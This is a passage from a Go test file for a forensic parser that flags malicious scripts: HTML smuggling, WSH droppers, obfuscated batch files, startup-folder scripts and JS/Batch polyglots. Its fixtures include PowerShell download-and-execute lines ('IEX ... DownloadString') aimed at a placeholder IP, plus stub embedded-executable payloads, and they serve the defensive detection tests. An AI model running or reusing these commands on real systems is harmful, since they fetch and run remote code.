	oleB64 := base64.StdEncoding.EncodeToString([]byte{0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1, 0x00, 0x00, 0x00, 0x00})
	lnkB64 := base64.StdEncoding.EncodeToString([]byte{0x4c, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00})
	elfB64 := base64.StdEncoding.EncodeToString([]byte("\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00"))

	cases := []struct {
		name      string
		html      string
		wantMagic string
	}{
		{"iframe_pe", `<iframe src="data:application/x-msdownload;base64,` + peB64 + `"></iframe>`, "pe_executable"},
		{"embed_ole2", `<embed src="data:application/vnd.ms-excel;base64,` + oleB64 + `">`, "ole2"},
		{"object_lnk", `<object data="data:application/octet-stream;base64,` + lnkB64 + `"></object>`, "lnk"},
		{"a_elf", `<a href="data:application/octet-stream;base64,` + elfB64 + `" download="agent.elf">dl</a>`, "elf"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			r := AnalyzeContent("delivery.html", []byte(tc.html))
			if !r.Suspicious || !r.HighRisk {
				t.Fatalf("expected suspicious high-risk result, got %+v", r)
			}
			if r.SmuggledMagic != tc.wantMagic {
				t.Errorf("SmuggledMagic = %q, want %q", r.SmuggledMagic, tc.wantMagic)
			}
			if !strings.Contains(strings.Join(r.Indicators, ","), "html_smuggling") {
				t.Errorf("missing html_smuggling indicator: %v", r.Indicators)
			}
		})
	}
}

func TestBenignHTMLDataURIsReturnZeroEvents(t *testing.T) {
	dir := t.TempDir()
	p := New()

	pngBytes := append([]byte{0x89, 'P', 'N', 'G', '\r', '\n', 0x1a, '\n'}, bytes.Repeat([]byte{0x00}, 24)...)
	pngB64 := base64.StdEncoding.EncodeToString(pngBytes)
	woffBytes := append([]byte("wOF2"), bytes.Repeat([]byte{0x01}, 24)...)
	woffB64 := base64.StdEncoding.EncodeToString(woffBytes)
	cssB64 := base64.StdEncoding.EncodeToString([]byte("body { color: #333; font-family: sans-serif; }"))

	benignHTML := `<!DOCTYPE html><html><head>
<link rel="stylesheet" href="data:text/css;base64,` + cssB64 + `">
<style>@font-face { font-family: 'Demo'; src: url(data:font/woff2;base64,` + woffB64 + `); }</style>
</head><body>
<img src="data:image/png;base64,` + pngB64 + `" alt="logo">
<a href="https://portal.example.test/reports/q1.xlsm">View Report</a>
<a download="chart.png" href="data:image/png;base64,` + pngB64 + `">Save Chart</a>
<a download="export.csv" href="data:text/csv;base64,` + base64.StdEncoding.EncodeToString([]byte("id,name\n1,alice\n")) + `">Export CSV</a>
</body></html>`

	rel := "Users/alice/Documents/dashboard.html"
	full := writeTempScript(t, dir, rel, []byte(benignHTML))
	res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 0 {
		t.Fatalf("expected 0 events for benign HTML with image/font/CSS data URIs, got %d (%+v)", len(res.Events), res.Events)
	}
}

func TestBrowserExtensionMinifiedJSSuppressedWhileStandaloneWSHDetected(t *testing.T) {
	dir := t.TempDir()
	p := New()

	// Minified JS bundle containing strings that would trigger WSH jscript
	// heuristics (powershell, cmd.exe /c, ActiveXObject, .Exec) if treated as WSH.
	minifiedExtJS := `var _0x1=function(){var hint="powershell.exe -nop";var c="cmd.exe /c dir";var r=/foo/.exec(c);var x=new ActiveXObject("WScript.Shell");x.Run(hint);};`

	extPaths := []string{
		"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Extensions/hdokiejnpimakedhajhdlcegeplioahd/4.152.3_0/background.js",
		"Users/alice/AppData/Local/Google/Chrome/User Data/Profile 1/Extensions/hdokiejnpimakedhajhdlcegeplioahd/4.152.3_0/background-redux-new.js",
		"Users/alice/AppData/Local/Microsoft/Edge/User Data/Default/Extensions/aabbccddeeffgghhiijjkkllmmnnoopp/1.2.3_0/bundle.js",
		"Users/alice/AppData/Local/BraveSoftware/Brave-Browser/User Data/Default/Extensions/aabbccddeeffgghhiijjkkllmmnnoopp/2.0_0/bg.js",
		"Users/alice/AppData/Roaming/Mozilla/Firefox/Profiles/abcd1234.default-release/extensions/addon@example.org/background.js",
	}
	for _, rel := range extPaths {
		if p.Detect(rel) {
			t.Errorf("Detect(%q) = true, want false (browser extension JS should be skipped)", rel)
		}
		full := writeTempScript(t, dir, rel, []byte(minifiedExtJS))
		res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
		if err != nil {
			t.Fatalf("ParseWithContext(%q): %v", rel, err)
		}
		if len(res.Events) != 0 {
			t.Errorf("expected 0 events for browser extension JS %q, got %d (%+v)", rel, len(res.Events), res.Events)
		}
	}

	// Standalone WSH JS in user directories MUST still be detected.
	wshDropper := `var sh = new ActiveXObject("WScript.Shell"); sh.Run("powershell.exe -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.45/p.ps1')", 0, false);`
	standalonePaths := []string{
		"Users/alice/Downloads/dropper.js",
		"Users/alice/Desktop/invoice.js",
		"Users/alice/AppData/Local/Temp/stage.js",
		"Users/alice/AppData/Roaming/updater.js",
		"ProgramData/helper.js",
	}
	for _, rel := range standalonePaths {
		if !p.Detect(rel) {
			t.Errorf("Detect(%q) = false, want true", rel)
		}
		full := writeTempScript(t, dir, rel, []byte(wshDropper))
		res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
		if err != nil {
			t.Fatalf("ParseWithContext(%q): %v", rel, err)
		}
		if len(res.Events) != 1 || res.Events[0].EventType != model.EventScriptTriage {
			t.Errorf("expected 1 EventScriptTriage for standalone WSH %q, got %d (%+v)", rel, len(res.Events), res.Events)
		}
	}
}

func TestOIDStringsNotExtractedAsIPs(t *testing.T) {
	// Malicious PowerShell script embedding X.509/ASN.1 OIDs, version tuples,
	// leading-zero quads, AND real external + internal IPv4 IOCs.
	ps := `
# Certificate OIDs:
$oids = @(
    "2.5.29.19",
    "2.5.29.14",
    "2.5.4.3",
    "1.2.840.113549.1.1.11",
    "1.3.6.1.5.5.7",
    "1.3.6.1.4.1",
    "1.3.6.1",
    "1.3.14.3",
    "2.16.840.1",
    "2.23.140.1",
    "0.1.2.3",
    "01.2.3.4",
    "10.01.2.3",
    "10.20.30.40.50"
)
IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.45/stage.ps1')
Invoke-WebRequest http://10.10.10.5:8080/beacon
`
	res := AnalyzeContent("Users/alice/Downloads/cert_loader.ps1", []byte(ps))
	if !res.Suspicious {
		t.Fatal("expected suspicious PowerShell script")
	}

	gotSet := map[string]bool{}
	for _, ip := range res.IPs {
		gotSet[ip] = true
	}

	for _, want := range []string{"203.0.113.45", "10.10.10.5"} {
		if !gotSet[want] {
			t.Errorf("expected real IP %q in res.IPs, got %v", want, res.IPs)
		}
	}

	forbidden := []string{
		"2.5.29.19", "2.5.29.14", "2.5.4.3",
		"1.2.840.113", "549.1.1.11",
		"1.3.6.1", "3.6.1.5", "6.1.5.5", "1.5.5.7", "3.6.1.4", "6.1.4.1",
		"1.3.14.3", "2.16.840.1", "2.23.140.1",
		"0.1.2.3", "01.2.3.4", "10.01.2.3",
		"10.20.30.40", "20.30.40.50",
	}
	for _, bad := range forbidden {
		if gotSet[bad] {
			t.Errorf("OID/invalid tuple %q falsely extracted as IP in %v", bad, res.IPs)
		}
	}

	// Verify IsExternalIPv4 also rejects OIDs and leading zeros while preserving
	// private IP exclusion for Received-header callers.
	if !IsExternalIPv4("203.0.113.45") {
		t.Error("IsExternalIPv4(203.0.113.45) = false, want true")
	}
	for _, bad := range []string{"2.5.29.19", "2.5.29.14", "2.5.4.3", "1.3.6.1", "1.3.14.3", "2.23.140.1", "0.1.2.3", "01.2.3.4", "10.10.10.5"} {
		if IsExternalIPv4(bad) {
			t.Errorf("IsExternalIPv4(%q) = true, want false", bad)
		}
	}
}

func TestBatchObfuscationEmbeddedPayloadAndStartupFolder(t *testing.T) {
	dir := t.TempDir()
	p := New()

	// 1. BatCloak-style %var% substitution + ::: embedded huge Base64 payload (simulated ~64 KiB).
	var obfBuf strings.Builder
	obfBuf.WriteString("@echo off\r\n")
	for i := 0; i < 25; i++ {
		obfBuf.WriteString("set \"k" + strconv.Itoa(i) + "=ab\"\r\n")
	}
	obfBuf.WriteString("echo ")
	for i := 0; i < 25; i++ {
		obfBuf.WriteString("%k" + strconv.Itoa(i) + "%")
	}
	obfBuf.WriteString("\r\n")
	// Add a ~64 KiB ::: embedded Base64 payload line.
	b64Chunk := base64.StdEncoding.EncodeToString([]byte("EncryptedStage2Payload-0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz+/=="))
	obfBuf.WriteString(":::")
	for i := 0; i < 600; i++ {
		obfBuf.WriteString(b64Chunk)
	}
	obfBuf.WriteString("\r\n")

	obfRel := "Users/alice/Downloads/installer_stage.bat"
	obfFull := writeTempScript(t, dir, obfRel, []byte(obfBuf.String()))
	obfRes, err := p.ParseWithContext(obfFull, parsers.ParseContext{EvidencePath: obfRel})
	if err != nil {
		t.Fatalf("ParseWithContext(obf bat) error: %v", err)
	}
	if len(obfRes.Events) != 1 || obfRes.Coverage.Mapped != 1 {
		t.Fatalf("obfuscated bat: got %d events (cov=%+v), want 1", len(obfRes.Events), obfRes.Coverage)
	}
	ev := obfRes.Events[0]
	if ev.EventType != model.EventScriptTriage || ev.Extra["script_kind"] != "batch" {
		t.Errorf("unexpected event/kind: %q / %q", ev.EventType, ev.Extra["script_kind"])
	}
	if !strings.Contains(ev.Extra["indicators"], "obfuscated_batch") {
		t.Errorf("indicators = %q, want obfuscated_batch", ev.Extra["indicators"])
	}
	if !strings.Contains(ev.Extra["indicators"], "embedded_b64_payload") {
		t.Errorf("indicators = %q, want embedded_b64_payload", ev.Extra["indicators"])
	}
	if ev.Extra["severity_hint"] != "high" {
		t.Errorf("severity_hint = %q, want high", ev.Extra["severity_hint"])
	}
	if ev.Extra["rel_path"] != obfRel || ev.FilePath != obfRel {
		t.Errorf("rel_path/FilePath = %q / %q, want %q", ev.Extra["rel_path"], ev.FilePath, obfRel)
	}
	// Never dump raw huge payload bodies into RawEvidence or decoded_preview.
	if len(obfRes.Raw) != 1 || len(obfRes.Raw[0].Raw) > 2100 {
		t.Errorf("raw evidence not tightly bounded for huge batch payload: len=%d", len(obfRes.Raw[0].Raw))
	}
	if len(ev.Extra["decoded_preview"]) > maxPreviewBytes+16 {
		t.Errorf("decoded_preview too large: len=%d", len(ev.Extra["decoded_preview"]))
	}

	// 2. Variable-slicing obfuscation (%var:~0,1%) in .cmd.
	sliceBat := "@echo off\r\n" +
		"set \"abc=abcdefghijklmnopqrstuvwxyz0123456789\"\r\n" +
		"%abc:~15,1%%abc:~14,1%%abc:~22,1%%abc:~4,1%%abc:~17,1%\r\n"
	sliceRes := AnalyzeContent("Users/alice/Temp/loader.cmd", []byte(sliceBat))
	if !sliceRes.Suspicious || !strings.Contains(strings.Join(sliceRes.Indicators, ","), "obfuscated_batch") {
		t.Errorf("variable-slicing .cmd not flagged as obfuscated_batch: %+v", sliceRes)
	}

	// 3. Startup folder .bat (short non-obfuscated script) must still emit EventScriptTriage with in_startup_folder=true.
	startupRel := `Users/alice/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/updater.bat`
	startupFull := writeTempScript(t, dir, startupRel, []byte("@echo off\r\nstart /b helper.exe\r\n"))
	startupRes, err := p.ParseWithContext(startupFull, parsers.ParseContext{EvidencePath: startupRel})
	if err != nil {
		t.Fatalf("ParseWithContext(startup bat) error: %v", err)
	}
	if len(startupRes.Events) != 1 {
		t.Fatalf("startup bat: got %d events, want 1", len(startupRes.Events))
	}
	sev := startupRes.Events[0]
	if sev.EventType != model.EventScriptTriage || sev.Extra["in_startup_folder"] != "true" {
		t.Errorf("startup bat unexpected event/extra: type=%q extra=%+v", sev.EventType, sev.Extra)
	}
	if !strings.Contains(sev.Extra["indicators"], "startup_folder_script") {
		t.Errorf("startup bat indicators = %q, want startup_folder_script", sev.Extra["indicators"])
	}
	if sev.FilePath != startupRel || sev.Extra["rel_path"] != startupRel {
		t.Errorf("startup bat path = %q / rel_path = %q, want %q", sev.FilePath, sev.Extra["rel_path"], startupRel)
	}

	// 4. Startup folder with Windows backslashes and obfuscated batch content.
	bsStartupPath := `C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\stealth.bat`
	bsRes := AnalyzeContent(bsStartupPath, []byte(obfBuf.String()))
	if !bsRes.Suspicious || !bsRes.InStartupFolder || bsRes.EventType != model.EventScriptTriage {
		t.Errorf("backslash startup obfuscated bat unexpected: %+v", bsRes)
	}
	bsInds := strings.Join(bsRes.Indicators, ",")
	for _, want := range []string{"embedded_b64_payload", "obfuscated_batch", "startup_folder_script"} {
		if !strings.Contains(bsInds, want) {
			t.Errorf("backslash startup bat indicators = %q, missing %q", bsInds, want)
		}
	}

	// 5. Benign normal .bat using standard env vars, DATE slice, and decorative comment dividers must return 0 events.
	var benignBuf strings.Builder
	benignBuf.WriteString("@echo off\r\n")
	benignBuf.WriteString(":: " + strings.Repeat("=", 320) + "\r\n")
	benignBuf.WriteString("echo Building release on %DATE:~0,4%-%DATE:~5,2%\r\n")
	for i := 0; i < 25; i++ {
		benignBuf.WriteString("if exist \"%TEMP%\\stage_" + strconv.Itoa(i) + ".tmp\" del \"%TEMP%\\stage_" + strconv.Itoa(i) + ".tmp\"\r\n")
	}
	benignBuf.WriteString("echo Done for %USERNAME% in %USERPROFILE%\r\n")
	benignRel := "Users/alice/Documents/normal_build.bat"
	benignFull := writeTempScript(t, dir, benignRel, []byte(benignBuf.String()))
	benignRes, err := p.ParseWithContext(benignFull, parsers.ParseContext{EvidencePath: benignRel})
	if err != nil {
		t.Fatalf("ParseWithContext(benign bat) error: %v", err)
	}
	if len(benignRes.Events) != 0 {
		t.Errorf("benign normal .bat emitted %d events (%+v), want 0", len(benignRes.Events), benignRes.Events)
	}
}

func TestPolyglotJSBatchAndEmbeddedBase64PE(t *testing.T) {
	// Polyglot JS/Batch dropper: batch character-lookup table inside /* ... */
	// comment + embedded Base64-encoded PE header (TVqQ...).
	peBlob := append([]byte("MZ\x90\x00\x03\x00\x00\x00"), bytes.Repeat([]byte{0x41}, 256)...)
	b64PE := base64.StdEncoding.EncodeToString(peBlob)
	polyglot := `/*
@echo off
set a0=p
set a1=o
set a2=w
set a3=e
set a4=r
set a5=s
set a6=h
set a7=e
set a8=l
set a9=l
*/
var stage = "` + b64PE + `";
`
	res := AnalyzeContent("Users/analyst/Downloads/loader.js", []byte(polyglot))
	if !res.Suspicious {
		t.Fatal("expected polyglot JS/Batch with embedded Base64 PE to be flagged")
	}
	joined := strings.Join(res.Indicators, ",")
	if !strings.Contains(joined, "polyglot_js_batch_obfuscation") {
		t.Errorf("missing polyglot_js_batch_obfuscation in %q", joined)
	}
	if !strings.Contains(joined, "embedded_base64_pe_payload") {
		t.Errorf("missing embedded_base64_pe_payload in %q", joined)
	}
	// Benign JS with normal comments must remain clean.
	benignJS := "/* Utility helper */\nfunction greet(name) { return 'hello ' + name; }\n"
	if r := AnalyzeContent("Users/analyst/app.js", []byte(benignJS)); r.Suspicious {
		t.Errorf("benign JS must not trigger polyglot detection: %+v", r.Indicators)
	}
}
